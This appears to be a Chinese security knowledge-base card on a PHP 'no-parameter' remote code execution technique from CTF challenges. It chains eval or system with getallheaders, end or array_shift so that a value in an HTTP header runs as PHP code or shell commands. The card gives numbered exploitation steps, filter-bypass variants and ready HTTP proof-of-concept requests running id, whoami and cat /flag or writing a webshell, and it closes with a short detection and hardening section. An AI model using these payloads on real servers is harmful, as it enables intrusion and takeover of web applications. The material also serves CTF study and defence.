---
id: web-php-rce-no-param-header-channel-end-array-shift
title: 无参数 RCE 请求头通道：eval(end(getallheaders())) 取最后请求头执行，pos/current 被禁时用 array_shift+die 组合
type: scenario
domain: web
path: web/php/rce
technique: php-no-param-header-channel-rce
aliases:
- eval(end(getallheaders()))
- 请求头无参数 RCE
- apache_request_headers 无参 RCE
- array_shift(apache_request_headers())
- die(array_shift(...)) 回显
- 无参数命令执行请求头
tags:
- php
- rce
- no-parameter
- eval
- getallheaders
- apache-request-headers
- array-shift
- request-header
- filter-bypass
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:08:58+08:00'
  notes: 已对照原文与19张截图核对；修正 getallheaders/apache_request_headers 别名方向；原文版本为测试环境（PHP 7.2.1 Apache DAS 题），未写受影响版本
---

## 一句话结论

当 `eval` 前的正则只允许「无参函数调用链」（`';' === preg_replace('/[^\W]+\((?R)?\)/', '', $input)`）时，`getallheaders()`/`apache_request_headers()` 本身就是无参函数，返回的请求头数组键值完全由客户端控制；用 `end()` 取最后一个请求头的值（或 `array_shift()` 取第一个），再交给 `eval`/`system`，即可把请求头变成任意 PHP 代码与系统命令。

## 原理

- 无参数 RCE 的校验式把匹配 `[^\W]+\((?R)?\)` 的裸函数调用（含递归嵌套的裸调用参数）全部删除后要求只剩 `;`。`eval(end(getallheaders()));` 中的 `getallheaders()`、`end(...)`、`eval(...)` 都是“无参调用链”，能通过校验；而 `system('id')` 带字符串参数，不能。
- `getallheaders()` 返回本次请求全部 HTTP 头组成的关联数组，头的名字与值都来自客户端，是外部可控数据。`end()` 把数组内部指针移到最后一个元素并返回其值，所以在请求末尾追加 `flag: system('id');` 后，`end(getallheaders())` 就等于字符串 `system('id');`，被外层 `eval` 当作 PHP 代码执行。
- 为什么成立：正则限制的是「调用语法形态」，不限制数据来源；`getallheaders()` 把另一通道（请求头）的数据带入被求值的代码，校验器没有覆盖这种数据流。它是无参数 RCE 中最常用的“外部数据入口”之一，与 `get_defined_vars()`（变量入口）、`session_id()`（Cookie 入口）互补。
- `getallheaders()` 是 `apache_request_headers()` 的别名（两者行为等价）。原文实测：`getallheaders` 在 Apache 环境可用；`apache_request_headers` 版本在 PHP 7.2.1 + Apache（Windows）下打通，PHP 7 以下未复现成功——头数组函数的可用性与 SAPI/PHP 版本有关，FPM 环境下部分版本需 PHP 7.3+。
- 过滤对抗（DAS NoRCE 题）：`pos`/`current`/`pop` 被黑名单禁用时，`array_shift()` 同样能取数组第一个元素（并重排索引）；`echo`/`print_r`/`var_dump` 被禁用时，`die()`（`exit` 别名）可直接输出参数；`system(array_shift(apache_request_headers()))` 甚至不需要 `eval` 即可执行请求头中的命令。头顺序受客户端控制，把代码头放在最后一个用 `end()`、放在最前用 `array_shift()`；若中间代理会重排头，优先 `array_shift` + 自选首个头。

## 触发条件

- 存在 `eval($_GET[...])` / `eval($_POST[...])` 等动态求值入口，且前置校验正确地对原串执行了“只允许无参函数调用”的正则（不是校验副本漏掉参数的那种场景）。
- `getallheaders`/`apache_request_headers` 未被 `disable_functions` 禁用，且当前 SAPI 支持（Apache 模块环境最稳定）。
- 目标未禁用 `eval`/`system`/`die` 等被链式调用的函数，命令输出可回显。

## 利用步骤

1. 提交 `var_dump(getallheaders());` 探测：能通过正则并回显头数组，说明头通道可用、函数未被禁用。`getallheaders()` 作为 `var_dump` 的嵌套裸调用参数，同样满足 `(?R)` 递归规则。
2. 提交 `?code=eval(end(getallheaders()));`，并在请求最后追加自定义头 `flag: system('id');`，观察命令输出。
3. 把自定义头值换成读 flag 的命令（如 `system('cat /flag');`）或写 WebShell 的 PHP 代码。
4. 若 `pos`/`current`/`end` 被过滤：改用 `?exp=system(array_shift(apache_request_headers()));`，自定义头放请求最前；若输出函数被过滤，先用 `?exp=die(array_shift(apache_request_headers()));` 回显确认取值。
5. 若 `getallheaders` 被杀，换 `getenv()`（PHP 7.1+ 无参读取全部环境变量）等其它无参数据入口。

## PoC

严格无参校验下的请求头 eval：

```http
GET /1.php?code=eval(end(getallheaders())); HTTP/1.1
Host: target
flag: system('id');
```

响应中出现 `uid=33(www-data) ...` 即命令执行成功（原文图 5 回显）。

过滤绕过变体（DAS NoRCE：`pos`/`current`/`pop`、`echo`/`print_r`/`var_dump` 均被黑名单禁用）：

```http
GET /no.php?exp=system(array_shift(apache_request_headers())); HTTP/1.1
Host: target
flag: whoami
```

响应直接回显 `whoami` 结果（原文图 19）。回显确认可用 `?exp=die(array_shift(apache_request_headers()));`。

服务端校验等价代码形态：

```php
if (';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['code'])) {
    eval($_GET['code']);
}
```

## 变体与关联

- [[web-php-rce-eval-getallheaders-no-param-function-call]]：同一函数族但利用点不同——那张卡是「校验副本、执行原串」导致 `implode(getallheaders())` 变体（带参数）也能执行；本卡是校验正确执行仍可通过的 `end`/`array_shift` 无参通道，两者针对的目标代码形态与 PoC 不同。
- [[web-php-rce-no-param-get-defined-vars]]：变量通道（GET/POST/COOKIE 经 `get_defined_vars` 进入代码）。
- [[web-php-rce-no-param-localeconv-scandir-chdir]]：无引号无数字的文件系统链。
- 变体：按位置取头 `next`/`current`/`reset`/`array_shift`；`getenv()`（PHP 7.1+ 无参返回全部环境变量）可作另一数据入口；`eval` 可换成 `assert`、`create_function` 等动态执行 sink。
- 边界：部分 SAPI 下 `getallheaders` 不存在；请求头可能被代理重排或过滤；`disable_functions` 若覆盖头数组函数则通道失效。

## 检测与防御

- 检测：eval 参数中出现 `getallheaders`、`apache_request_headers`、`end(`、`array_shift(`、`die(` 组合；请求头值包含 PHP 代码或系统命令语法（引号、分号、`system` 等）；响应中回显命令结果。
- 修复：禁止对用户输入 `eval`；确需动态求值时使用固定的业务函数白名单并重新构造调用，而不是执行原串；「只允许无参函数」不是安全边界，它恰好放行了 `getallheaders`/`get_defined_vars`/`session_id` 这类数据入口。
- 加固：`disable_functions` 覆盖 `getallheaders`、`apache_request_headers`、`get_defined_vars`、`system` 等；对请求头做字符集与长度校验；Web 进程降权、`open_basedir` 限制。
